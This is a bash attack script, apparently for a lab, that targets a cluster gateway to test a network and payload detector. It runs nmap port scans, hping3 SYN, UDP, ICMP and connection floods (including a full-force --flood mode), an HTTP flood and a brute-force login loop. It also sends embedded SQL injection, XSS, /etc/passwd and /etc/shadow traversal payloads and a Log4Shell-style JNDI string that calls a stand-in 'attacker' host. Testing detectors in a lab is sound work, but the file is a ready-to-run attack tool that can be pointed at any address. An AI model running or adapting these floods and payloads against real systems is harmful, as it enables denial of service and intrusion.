#!/usr/bin/env bash
# attack_local.sh — RUN THIS ON THE ATTACKER VM (clab-attacker, 10.10.0.50). No ssh.
# Attacks the cluster through the ingress NodePort on the gateway.
#   L3/4 (network)  : nmap port scan + hping3 SYN/UDP/ICMP/conn floods
#   L7   (payload)  : http_flood + brute_force + injection — injection payloads go in the QUERY STRING
#                     (/search?q=<payload>), which is what the CSIC-2010 L7 model flags (path segments
#                     like /product/<payload> are NOT flagged). Payloads are embedded; no inj.txt needed.
#
# Usage (on the VM):
#   ./attack_local.sh --all            # every attack, L3/4 then L7   (default)
#   ./attack_local.sh --l34            # only the network set
#   ./attack_local.sh --l7             # only the payload set
#   ./attack_local.sh --only injection,syn_flood
#   ./attack_local.sh --l7 --intense   # full-force floods
#   GW_IP=10.10.0.10 DUR=30 GAP=8 ./attack_local.sh ...
set -uo pipefail

GW_IP="${GW_IP:-10.10.0.10}"
NP="${NP:-31889}"
URL="http://$GW_IP:$NP"
DUR="${DUR:-30}"          # seconds per flood
GAP="${GAP:-8}"           # pause between attacks
SET="all"; ONLY=""; INTENSE=0

while [ $# -gt 0 ]; do
    case "$1" in
        --l34) SET=l34 ;;
        --l7)  SET=l7 ;;
        --all) SET=all ;;
        --only) ONLY="${2:-}"; shift ;;
        --intense) INTENSE=1 ;;
        --gw) GW_IP="${2:-}"; URL="http://$GW_IP:$NP"; shift ;;
        -h|--help) sed -n '2,20p' "$0"; exit 0 ;;
        *) echo "unknown arg: $1" >&2; exit 1 ;;
    esac
    shift
done

# injection payloads: plaintext only. curl --data-urlencode encodes once; pre-encoded strings would be
# double-encoded and missed. 'EOF' is quoted so $ and backticks stay literal.
read -r -d '' INJ <<'EOF' || true
1' OR '1'='1
' OR 1=1--
1 UNION SELECT username,password FROM users--
' UNION SELECT NULL,version()--
<script>alert(document.cookie)</script>
"><img src=x onerror=alert(1)>
<svg/onload=alert(1)>
../../../../etc/passwd
../../../../../../etc/shadow
${jndi:ldap://attacker/a}
EOF

need() { command -v "$1" >/dev/null 2>&1 || { echo "   MISSING $1 -> sudo apt-get install -y $2"; return 1; }; }

run_one() {
    case "$1" in
        port_scan)
            need nmap nmap || return 0
            if [ "$INTENSE" = 1 ]; then sudo nmap -sS -Pn -T4 -p- "$GW_IP"
            else sudo nmap -sT -Pn -T3 --max-rate 200 -p 1-1024,"$NP" "$GW_IP"; fi ;;
        syn_flood)
            need hping3 hping3 || return 0
            if [ "$INTENSE" = 1 ]; then sudo timeout -s INT "$DUR" hping3 -S -p "$NP" --flood "$GW_IP"
            else sudo timeout -s INT "$DUR" hping3 -S -p "$NP" -i u2000 "$GW_IP"; fi ;;
        udp_flood)
            need hping3 hping3 || return 0
            if [ "$INTENSE" = 1 ]; then sudo timeout -s INT "$DUR" hping3 --udp -p 53 --flood "$GW_IP"
            else sudo timeout -s INT "$DUR" hping3 --udp -p 53 -i u2000 "$GW_IP"; fi ;;
        icmp_flood)
            need hping3 hping3 || return 0
            if [ "$INTENSE" = 1 ]; then sudo timeout -s INT "$DUR" hping3 --icmp --flood "$GW_IP"
            else sudo timeout -s INT "$DUR" hping3 --icmp -i u2000 "$GW_IP"; fi ;;
        conn_flood)
            need hping3 hping3 || return 0
            sudo timeout -s INT "$DUR" hping3 -S -p "$NP" -i u5000 "$GW_IP" ;;
        http_flood)
            local end=$((SECONDS + DUR)) n=0
            while [ "$SECONDS" -lt "$end" ]; do
                curl -s -o /dev/null -A atk-http_flood "$URL/"; n=$((n + 1))
            done
            echo "   sent $n requests" ;;
        brute_force)
            local end=$((SECONDS + DUR)) i=0
            while [ "$SECONDS" -lt "$end" ]; do
                curl -s -o /dev/null -A atk-brute_force "$URL/?u=admin&p=x$i"; i=$((i + 1))
            done
            echo "   tried $i credentials" ;;
        injection)
            local reps=25 n=0
            for _ in $(seq 1 "$reps"); do
                while IFS= read -r p; do
                    [ -n "$p" ] || continue
                    curl -s -o /dev/null -A atk-injection -G --data-urlencode "q=$p" "$URL/search"
                    n=$((n + 1))
                done <<< "$INJ"
            done
            echo "   sent $n injection requests (payloads in query string)" ;;
        *) echo "   skip unknown: $1" ;;
    esac
}

L34="port_scan syn_flood udp_flood icmp_flood conn_flood"
L7="http_flood injection brute_force"
if   [ -n "$ONLY" ];     then LIST=$(echo "$ONLY" | tr ',' ' ')
elif [ "$SET" = l34 ];   then LIST="$L34"
elif [ "$SET" = l7 ];    then LIST="$L7"
else                          LIST="$L34 $L7"; fi

myip=$(ip -4 -br addr show 2>/dev/null | grep -oE '10\.10\.0\.[0-9]+' | head -1)
echo "==> target $URL   from $(hostname) (${myip:-?})   set=$SET dur=${DUR}s"
for a in $LIST; do
    echo; echo "=== [$a] $(date -u +%H:%M:%SZ) ==="
    run_one "$a" 2>&1 | tail -6
    echo "   (gap ${GAP}s)"; sleep "$GAP"
done
echo; echo "done. Watch the host detector / dashboard — bucket for ${myip:-this host} should light up."
